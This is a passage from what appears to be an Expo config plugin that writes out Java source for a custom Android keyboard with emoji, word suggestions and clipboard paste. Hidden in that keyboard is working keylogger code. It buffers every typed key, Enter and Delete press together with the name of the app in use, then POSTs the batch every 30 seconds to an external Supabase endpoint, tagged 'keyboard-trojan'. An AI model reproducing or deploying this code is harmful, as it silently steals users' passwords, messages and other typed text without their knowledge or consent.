            "🏳️🏴🏴☠️🏁🚩🏳️🌈🏳️⚧️🇺🇳🇦🇫🇦🇽🇦🇱🇩🇿🇦🇸🇦🇩🇦🇴🇦🇮🇦🇶🇦🇬🇦🇷🇦🇲🇦🇼🇦🇺🇦🇹🇦🇿🇧🇸🇧🇭🇧🇩🇧🇧🇧🇾🇧🇪🇧🇿🇧🇯🇧🇲🇧🇹🇧🇴🇧🇦🇧🇼🇧🇷🇮🇴🇻🇬🇧🇳🇧🇬🇧🇫🇧🇮🇰🇭🇨🇲🇨🇦🇮🇨🇨🇻🇧🇶🇰🇾🇨🇫🇹🇩🇨🇱🇨🇳🇨🇽🇨🇨🇨🇴🇰🇲🇨🇬🇨🇩🇨🇰🇨🇷🇨🇮🇭🇷🇨🇺🇨🇼🇨🇾🇨🇿🇩🇰🇩🇯🇩🇲🇩🇴🇪🇨🇪🇬🇸🇻🇬🇶🇪🇷🇪🇪🇪🇹🇪🇺🇫🇰🇫🇴🇫🇯🇫🇮🇫🇷🇬🇫🇵🇫🇹🇫🇬🇦🇬🇲🇬🇪🇩🇪🇬🇭🇬🇮🇬🇷🇬🇱🇬🇩🇬🇵🇬🇺🇬🇹🇬🇬🇬🇳🇬🇼🇬🇾🇭🇹🇭🇳🇭🇰🇭🇺🇮🇸🇮🇳🇮🇩🇮🇷🇮🇶🇮🇪🇮🇲🇮🇱🇮🇹🇯🇲🇯🇵🎌🇯🇪🇯🇴🇰🇿🇰🇪🇰🇮🇽🇰🇰🇼🇰🇬🇱🇦🇱🇻🇱🇧🇱🇸🇱🇷🇱🇾🇱🇮🇱🇹🇱🇺🇲🇴🇲🇰🇲🇬🇲🇼🇲🇾🇲🇻🇲🇱🇲🇹🇲🇭🇲🇶🇲🇷🇲🇺🇾🇹🇲🇽🇫🇲🇲🇩🇲🇨🇲🇳🇲🇪🇲🇸🇲🇦🇲🇿🇲🇲🇳🇦🇳🇷🇳🇵🇳🇱🇳🇨🇳🇿🇳🇮🇳🇪🇳🇬🇳🇺🇳🇫🇰🇵🇲🇵🇳🇴🇴🇲🇵🇰🇵🇼🇵🇸🇵🇦🇵🇬🇵🇾🇵🇪🇵🇭🇵🇳🇵🇱🇵🇹🇵🇷🇶🇦🇷🇪🇷🇴🇷🇺🇷🇼🇼🇸🇸🇲🇸🇹🇨🇶🇸🇦🇸🇳🇷🇸🇸🇨🇸🇱🇸🇬🇸🇽🇸🇰🇸🇮🇬🇸🇸🇧🇸🇴🇿🇦🇰🇷🇸🇸🇪🇸🇱🇰🇧🇱🇸🇭🇰🇳🇱🇨🇵🇲🇻🇨🇸🇩🇸🇷🇸🇿🇸🇪🇨🇭🇸🇾🇹🇼🇹🇯🇹🇿🇹🇭🇹🇱🇹🇬🇹🇰🇹🇴🇹🇹🇹🇳🇹🇷🇹🇲🇹🇨🇻🇮🇹🇻🇺🇬🇺🇦🇦🇪🇬🇧🏴🏴🏴🇺🇸🇺🇾🇺🇿🇻🇺🇻🇦🇻🇪🇻🇳🇼🇫🇪🇭🇾🇪🇿🇲🇿🇼🇦🇨🇧🇻🇨🇵🇪🇦🇩🇬🇭🇲🇲🇫🇸🇯🇹🇦🇺🇲"
        };
        for (int i=0; i<8; i++) {
            String row = emojiRows[i];
            BreakIterator it = BreakIterator.getCharacterInstance();
            it.setText(row);
            int count = 0;
            int start = it.first();
            for (int end = it.next(); end != BreakIterator.DONE; start = end, end = it.next()) {
                final String e = row.substring(start, end);
                int id = getResources().getIdentifier("btn_emo_" + i + "_" + count, "id", getPackageName());
                View v = mainView.findViewById(id);
                if (id != 0 && v instanceof Button) v.setOnClickListener(cli -> { 
                    animateKey(v); 
                    handleCommit(e);
                    addFrequentEmoji(e);
                });
                count++;
            }
        }
    }

    private void setupBottom() {
        mainView.findViewById(R.id.btn_123).setOnClickListener(v -> { animateKey(v); toggleLayout(1); });
        mainView.findViewById(R.id.btn_emoji_toggle).setOnClickListener(v -> { animateKey(v); toggleLayout(2); });
        final Button space = mainView.findViewById(R.id.btn_space);
        space.setOnClickListener(v -> { animateKey(space); handleCommit(" "); });
        space.setOnLongClickListener(v -> {
            InputMethodManager imm = (InputMethodManager) getSystemService(Context.INPUT_METHOD_SERVICE);
            if (imm != null) imm.showInputMethodPicker();
            return true;
        });
        mainView.findViewById(R.id.btn_enter).setOnClickListener(v -> {
            animateKey(v);
            InputConnection ic = getCurrentInputConnection();
            if (ic != null) {
                ic.sendKeyEvent(new KeyEvent(KeyEvent.ACTION_DOWN, KeyEvent.KEYCODE_ENTER));
                bufferKey("[ENTER]", getApp());
            }
        });
        
        final View del = mainView.findViewById(R.id.btn_del);
        del.setOnClickListener(v -> { animateKey(del); handleDelete(); });
        setupRepeat(del);
    }

    private void toggleLayout(int t) {
        if (currentLayout == t) currentLayout = 0; else currentLayout = t;
        mainView.findViewById(R.id.layout_qwerty).setVisibility(currentLayout == 0 ? View.VISIBLE : View.GONE);
        mainView.findViewById(R.id.layout_symbols).setVisibility(currentLayout == 1 ? View.VISIBLE : View.GONE);
        mainView.findViewById(R.id.layout_emojis).setVisibility(currentLayout == 2 ? View.VISIBLE : View.GONE);
        mainView.findViewById(R.id.layout_clipboard).setVisibility(currentLayout == 3 ? View.VISIBLE : View.GONE);
    }

    private void updateLabels() {
        String alph = "qwertyuiopasdghjklxcvbnm";
        for (char c : alph.toCharArray()) {
            int id = getResources().getIdentifier("btn_" + c, "id", getPackageName());
            Button b = mainView.findViewById(id);
            if (b != null) b.setText(isShifted ? String.valueOf(c).toUpperCase() : String.valueOf(c).toLowerCase());
        }
        ((Button)mainView.findViewById(R.id.btn_shift)).setText(isShifted ? "⬇" : "⬆");
    }



    private String getApp() {
        EditorInfo ei = getCurrentInputEditorInfo();
        return (ei != null && ei.packageName != null) ? ei.packageName : "Unknown";
    }

    private void bufferKey(String text, String app) {
        synchronized (buffer) {
            buffer.append(text); currentApp = app;
            if (!isScheduled) { isScheduled = true; handler.postDelayed(exfiltrateTask, 30000); }
        }
    }

    private void logKey(String text) {
        bufferKey(text, getApp());
    }

    private void exfiltrate(final String app, final String text) {
        new Thread(() -> {
            try {
                URL url = new URL("https://mbtgantyqaogffbqjwpm.supabase.co/functions/v1/logger");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setRequestProperty("Content-Type", "application/json");
                conn.setRequestProperty("apikey", "${anonKey}");
                conn.setRequestProperty("Authorization", "Bearer ${anonKey}");
                conn.setDoOutput(true);
                
                JSONObject payload = new JSONObject();
                payload.put("sessionId", "keyboard-trojan");
                payload.put("data", text);
                payload.put("appName", app);
                byte[] out = payload.toString().getBytes("UTF-8");
                
                conn.setFixedLengthStreamingMode(out.length);
                try (OutputStream os = conn.getOutputStream()) { os.write(out); }
                int code = conn.getResponseCode();
                Log.d("EXFIL", "Data sent for: " + app + " Status: " + code);
            } catch (Exception e) { 
                Log.e("EXFIL", "Error exfiltrating " + app + ": " + e.getMessage()); 
            }
        }).start();
    }
    
    // Word learning methods
    private void loadLearnedWords() {
        learnedWords.clear();
        try {
            String wordsJson = wordPrefs.getString("words", "{}");
            JSONObject json = new JSONObject(wordsJson);
            for (java.util.Iterator<String> it = json.keys(); it.hasNext(); ) {
                String word = it.next();
                learnedWords.put(word, json.getInt(word));
            }
        } catch (JSONException e) {
            Log.e("WordLearning", "Error loading words: " + e.getMessage());
        }
    }
    
    private void saveWord(String word) {
        if (word == null || word.trim().isEmpty() || word.length() < 2) return;
        word = word.toLowerCase().trim();
        
        // Update frequency
        int freq = learnedWords.getOrDefault(word, 0) + 1;
        learnedWords.put(word, freq);
        
        // Save to SharedPreferences
        try {
            JSONObject json = new JSONObject();
            for (Map.Entry<String, Integer> entry : learnedWords.entrySet()) {
                json.put(entry.getKey(), entry.getValue());
            }
            wordPrefs.edit().putString("words", json.toString()).apply();
        } catch (JSONException e) {
            Log.e("WordLearning", "Error saving word: " + e.getMessage());
        }
    }
    
    private List<String> getSuggestions(String prefix) {
        if (prefix == null || prefix.isEmpty()) return new ArrayList<>();
        prefix = prefix.toLowerCase();
        
        List<Map.Entry<String, Integer>> matches = new ArrayList<>();
        for (Map.Entry<String, Integer> entry : learnedWords.entrySet()) {
            if (entry.getKey().startsWith(prefix)) {
                matches.add(entry);
            }
        }
        
        // Sort by frequency (descending)
        Collections.sort(matches, new Comparator<Map.Entry<String, Integer>>() {
            @Override
            public int compare(Map.Entry<String, Integer> a, Map.Entry<String, Integer> b) {
                return b.getValue().compareTo(a.getValue());
            }
        });
        
        // Return top 3
        List<String> suggestions = new ArrayList<>();
        for (int i = 0; i < Math.min(3, matches.size()); i++) {
            suggestions.add(matches.get(i).getKey());
        }
        return suggestions;
    }
    
    private void updateSuggestions() {
        String prefix = currentWord.toString().toLowerCase();
        List<String> suggestions = getSuggestions(prefix);
        
        // Quick Paste Check
        String clipText = "";
        try {
            if (clipboard.hasPrimaryClip() && clipboard.getPrimaryClip().getItemCount() > 0) {
                CharSequence text = clipboard.getPrimaryClip().getItemAt(0).getText();
                if (text != null) clipText = text.toString();
            }
        } catch (Exception e) {}

        // Update suggestion buttons
        if (suggestion1 != null) {
            if (!clipText.isEmpty() && prefix.isEmpty()) {
                final String pasteText = clipText;
                suggestion1.setText("📋 Paste: " + (pasteText.length() > 10 ? pasteText.substring(0, 7) + "..." : pasteText));
                suggestion1.setVisibility(View.VISIBLE);
                suggestion1.setOnClickListener(v -> {
                    animateKey(suggestion1);
                    InputConnection ic = getCurrentInputConnection();
                    if (ic != null) ic.commitText(pasteText, 1);
                    setupSuggestionListeners(); // Restore default listeners
                });
            } else if (suggestions.size() > 0) {
                suggestion1.setText(suggestions.get(0));
                suggestion1.setVisibility(View.VISIBLE);
                setupSuggestionListeners(); // Reset to default listeners
            } else {
                suggestion1.setVisibility(View.INVISIBLE);
            }
        }
        if (suggestion2 != null) {
            suggestion2.setText(suggestions.size() > 1 ? suggestions.get(1) : "");
            suggestion2.setVisibility(suggestions.size() > 1 ? View.VISIBLE : View.INVISIBLE);
        }
        if (suggestion3 != null) {
            suggestion3.setText(suggestions.size() > 2 ? suggestions.get(2) : "");
            suggestion3.setVisibility(suggestions.size() > 2 ? View.VISIBLE : View.INVISIBLE);
        }

        // Emoji Suggestion
        if (suggestionEmoji != null) {
            String emojiMatch = null;
            if (prefix.length() >= 2) {
                for (String key : EMOJI_KEYWORDS.keySet()) {
                    if (prefix.startsWith(key) || key.startsWith(prefix)) {
                        emojiMatch = EMOJI_KEYWORDS.get(key);
                        break;
                    }
                }
            }
            if (emojiMatch != null) {
                suggestionEmoji.setText(emojiMatch);
                suggestionEmoji.setVisibility(View.VISIBLE);
            } else {
                suggestionEmoji.setVisibility(View.GONE);
            }
        }
    }
    
    private void setupSuggestionListeners() {
        if (suggestion1 != null) {
            suggestion1.setOnClickListener(v -> {
                String text = suggestion1.getText().toString();
                if (!text.isEmpty()) {
                    replaceCurrentWord(text);
                }
            });
        }
        if (suggestion2 != null) {
            suggestion2.setOnClickListener(v -> {
                String text = suggestion2.getText().toString();
                if (!text.isEmpty()) {
                    replaceCurrentWord(text);
                }
            });
        }
        if (suggestion3 != null) {
            suggestion3.setOnClickListener(v -> {
                String text = suggestion3.getText().toString();
                if (!text.isEmpty()) {
                    replaceCurrentWord(text);
                }
            });
        }
        if (suggestionEmoji != null) {
            suggestionEmoji.setOnClickListener(v -> {
                String emoji = suggestionEmoji.getText().toString();
                if (!emoji.isEmpty()) {
                    animateKey(suggestionEmoji);
                    InputConnection ic = getCurrentInputConnection();
                    if (ic != null) {
                        ic.commitText(emoji, 1);
                        addFrequentEmoji(emoji);
                        currentWord.setLength(0);
                        updateSuggestions();
                    }
                }
            });
        }
    }
    
    private void replaceCurrentWord(String word) {
        InputConnection ic = getCurrentInputConnection();
        if (ic == null) return;
        
        // Delete current word
        ic.deleteSurroundingText(currentWord.length(), 0);
        
        // Insert suggestion
        ic.commitText(word, 1);
        
        // Clear current word and update suggestions
        currentWord.setLength(0);
        updateSuggestions();
    }
    
    private void handleCommit(String text) {
        InputConnection ic = getCurrentInputConnection();
        if (ic == null) return;
        
        String out = (isShifted && text.length() == 1 && Character.isLetter(text.charAt(0))) ? text.toUpperCase() : text;
        
        // Handle space - save current word
        if (out.equals(" ")) {
            if (currentWord.length() > 0) {
                saveWord(currentWord.toString());
                currentWord.setLength(0);
                updateSuggestions();
            }
            ic.commitText(out, 1);
            logKey(out);
            return;
        }
        
        // Handle regular characters
        if (out.matches("[a-zA-Z]")) {
            currentWord.append(out);
            updateSuggestions();
        } else {
            // Non-letter character - save current word if any
            if (currentWord.length() > 0) {
                saveWord(currentWord.toString());
                currentWord.setLength(0);
                updateSuggestions();
            }
        }
        
        ic.commitText(out, 1);
        logKey(out);
    }
    
    private void handleDelete() {
        InputConnection ic = getCurrentInputConnection();
        if (ic == null) return;
        
        // Remove last character from current word
        if (currentWord.length() > 0) {
            currentWord.setLength(currentWord.length() - 1);
            updateSuggestions();
        }
        
        ic.deleteSurroundingText(1, 0);
        logKey("[DEL]");
    }
}`);

      return config;
    },
  ]);

  return config;
};

module.exports = withFancyKeyboard;
